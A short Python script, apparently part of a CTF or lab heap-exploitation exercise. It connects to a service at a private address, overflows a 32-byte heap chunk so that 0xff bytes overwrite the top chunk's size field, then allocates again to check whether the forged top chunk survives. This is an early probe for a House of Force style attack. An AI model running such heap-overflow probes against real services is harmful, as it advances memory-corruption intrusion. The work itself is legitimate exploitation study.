#!/usr/bin/env python3
"""Determine whether the forged top chunk survives a normal allocation."""
import socket


def recvuntil(io, marker):
    data = b""
    while marker not in data:
        block = io.recv(4096)
        if not block:
            return data
        data += block
    return data


def line(io, data):
    io.sendall(data + b"\n")


with socket.create_connection(("172.31.102.101", 10172), timeout=10) as io:
    recvuntil(io, b"legacy> ")
    line(io, b"alloc 0 32")
    recvuntil(io, b"legacy> ")
    line(io, b"write 0")
    recvuntil(io, b"write.len> ")
    line(io, b"48")
    recvuntil(io, b"write.data> send 48 raw bytes:\n")
    io.sendall(b"A" * 0x28 + b"\xff" * 8)
    recvuntil(io, b"legacy> ")
    line(io, b"alloc 1 32")
    print(recvuntil(io, b"legacy> ").decode(errors="replace"), end="")
